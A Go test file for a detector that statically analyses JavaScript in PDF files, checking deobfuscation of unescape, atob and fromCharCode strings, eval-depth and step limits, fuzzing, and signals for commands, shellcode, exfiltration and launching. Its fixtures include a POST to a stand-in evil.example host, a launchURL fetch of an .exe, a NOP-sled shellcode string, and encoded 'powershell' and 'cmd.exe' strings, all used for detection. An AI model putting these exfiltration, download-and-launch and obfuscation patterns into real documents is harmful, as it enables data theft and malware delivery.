package pdfjs

import (
	"strconv"
	"strings"
	"testing"
)

func analyze(src string) Result {
	return Analyze(src, DefaultLimits())
}

func hasSignal(sigs []Signal, token string) bool {
	for _, s := range sigs {
		if s.Token == token {
			return true
		}
	}
	return false
}

func TestUnescapeDecodes(t *testing.T) {
	res := analyze(`unescape("%68%74%74%70%3A%2F%2F%65%76%69%6C%2E%65%78%61%6D%70%6C%65%2F%61")`)
	found := false
	for _, s := range res.Strings {
		if strings.Contains(s, "http://evil.example/a") {
			found = true
		}
	}
	if !found {
		t.Fatalf("unescape not decoded: %q", res.Strings)
	}
	if !hasSignal(Classify(res, ""), TokenURL) {
		t.Fatalf("missing URL signal: %+v", Classify(res, ""))
	}
}

func TestNestedUnescapeAtob(t *testing.T) {
	// atob("cG93ZXJzaGVsbA==") = "powershell"; unescape wraps it.
	res := analyze(`x = atob("cG93ZXJzaGVsbA=="); y = unescape(x)`)
	joined := strings.Join(res.Strings, "|")
	if !strings.Contains(joined, "powershell") {
		t.Fatalf("atob not decoded: %q", res.Strings)
	}
	sigs := Classify(res, "")
	if !hasSignal(sigs, TokenCommand) {
		t.Fatalf("missing command signal: %+v", sigs)
	}
	if !hasSignal(sigs, TokenObfuscated) {
		t.Fatalf("missing obfuscated signal: %+v", sigs)
	}
}

func TestFromCharCode(t *testing.T) {
	res := analyze(`String.fromCharCode(0x63, 0x6d, 0x64, 0x2e, 0x65, 0x78, 0x65)`)
	joined := strings.Join(res.Strings, "|")
	if !strings.Contains(joined, "cmd.exe") {
		t.Fatalf("fromCharCode not decoded: %q", res.Strings)
	}
	if !hasSignal(Classify(res, ""), TokenCommand) {
		t.Fatal("missing command signal")
	}
}

func TestEvalUnwrapped(t *testing.T) {
	res := analyze(`eval(unescape("%61%6C%65%72%74%28%31%29"))`)
	if !res.Eval {
		t.Fatal("eval not recorded")
	}
	if res.EvalDepth != 1 {
		t.Fatalf("eval depth = %d, want 1", res.EvalDepth)
	}
	if !hasSignal(Classify(res, ""), TokenEval) {
		t.Fatal("missing eval signal")
	}
}

func TestEvalDepthCapped(t *testing.T) {
	// Ten nested eval() layers must stop at the depth cap without executing.
	src := "1"
	for i := 0; i < 10; i++ {
		src = "eval(" + strconv.Quote(src) + ")"
	}
	res := analyze(src)
	if res.EvalDepth > DefaultLimits().EvalDepth {
		t.Fatalf("eval depth = %d exceeds cap", res.EvalDepth)
	}
	if !res.Truncated {
		t.Fatal("expected the eval depth cap to truncate")
	}
}

func TestNestedUnescapeAtobCall(t *testing.T) {
	// "cG93ZXJzaGVsbA==" is "powershell"; unescape wraps the atob result.
	res := analyze(`unescape(atob("cG93ZXJzaGVsbA=="))`)
	joined := strings.Join(res.Strings, "|")
	if !strings.Contains(joined, "powershell") {
		t.Fatalf("nested atob/unescape = %q", res.Strings)
	}
}

func TestSplitJoinReverse(t *testing.T) {
	res := analyze(`x = "b-a".split("-").reverse().join("+")`)
	joined := strings.Join(res.Strings, "|")
	if !strings.Contains(joined, "a+b") {
		t.Fatalf("split/reverse/join = %q", res.Strings)
	}
}

func TestReplaceAndParseInt(t *testing.T) {
	res := analyze(`x = "a1a2".replace("a", "b"); y = parseInt("ff", 16) + ""`)
	joined := strings.Join(res.Strings, "|")
	if !strings.Contains(joined, "b1a2") {
		t.Fatalf("replace = %q", res.Strings)
	}
	found := false
	for _, s := range res.Strings {
		if s == "255" {
			found = true
		}
	}
	if !found {
		t.Fatalf("parseInt(ff,16) = %q", res.Strings)
	}
}

func TestParseIntBoundedTo32Bits(t *testing.T) {
	a := newAnalyzer(DefaultLimits())
	a.runSource(`ok = parseInt("2147483647"); over = parseInt("2147483648"); under = parseInt("-2147483649")`, 0)
	if v := a.env["ok"]; !v.isNum || v.num != 2147483647 {
		t.Fatalf("parseInt(MaxInt32) = %+v, want 2147483647", v)
	}
	for _, name := range []string{"over", "under"} {
		if v := a.env[name]; v.isNum {
			t.Fatalf("%s = %v, want unknown (out of 32-bit range)", name, v.num)
		}
	}
}

func TestShellcodeSignal(t *testing.T) {
	payload := strings.Repeat(`\x90`, 8) + strings.Repeat(`\xcc`, 4) + strings.Repeat(`\x41`, 20)
	src := `x = "` + payload + `"`
	sigs := Classify(analyze(src), src)
	if !hasSignal(sigs, TokenShellcode) {
		t.Fatalf("missing shellcode signal: %+v", sigs)
	}
}

func TestExfilAndLaunchSignals(t *testing.T) {
	src := `var x = new XMLHttpRequest(); x.open("POST", "http://evil.example/c"); x.send("d"); app.launchURL("http://evil.example/x.exe");`
	sigs := Classify(analyze(src), src)
	for _, token := range []string{TokenExfil, TokenLaunch, TokenURL} {
		if !hasSignal(sigs, token) {
			t.Errorf("missing %s in %+v", token, sigs)
		}
	}
}

func TestMalformedJSNeverPanics(t *testing.T) {
	cases := []string{
		"", "(", ")", "[[[[", "eval(", `"unterminated`, "\\", "a.b.c(",
		"String.fromCharCode(", "atob(", "unescape(", strings.Repeat("(", 10000),
		strings.Repeat("a+", 5000) + "b",
		`x = "` + strings.Repeat("A", 300000) + `"`,
	}
	for i, src := range cases {
		res := Analyze(src, DefaultLimits())
		_ = Classify(res, src)
		if i == 0 && len(res.Strings) != 0 {
			t.Fatalf("empty source produced strings: %v", res.Strings)
		}
	}
}

func TestStepBudget(t *testing.T) {
	limits := DefaultLimits()
	limits.Steps = 10
	res := Analyze(strings.Repeat(`unescape("a");`, 1000), limits)
	if !res.Truncated {
		t.Fatal("expected truncation")
	}
	if res.Steps > limits.Steps {
		t.Fatalf("steps = %d exceeds limit", res.Steps)
	}
}

func FuzzAnalyze(f *testing.F) {
	for _, s := range []string{
		"", `unescape("%41")`, `eval("1")`, `atob("QQ==")`,
		`String.fromCharCode(65)`, `x = "a".split("").reverse().join("")`,
		`a.replace(/x/g, "y")`, `\x90\x90`, "[[[[", `"`,
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		if len(src) > 1<<20 {
			t.Skip()
		}
		res := Analyze(src, DefaultLimits())
		_ = Classify(res, src)
	})
}

func TestUnescapeUnicodeUses16BitParse(t *testing.T) {
	if got, want := jsUnescape("%u0041%u00e9"), "Aé"; got != want {
		t.Fatalf("jsUnescape = %q, want %q", got, want)
	}
}
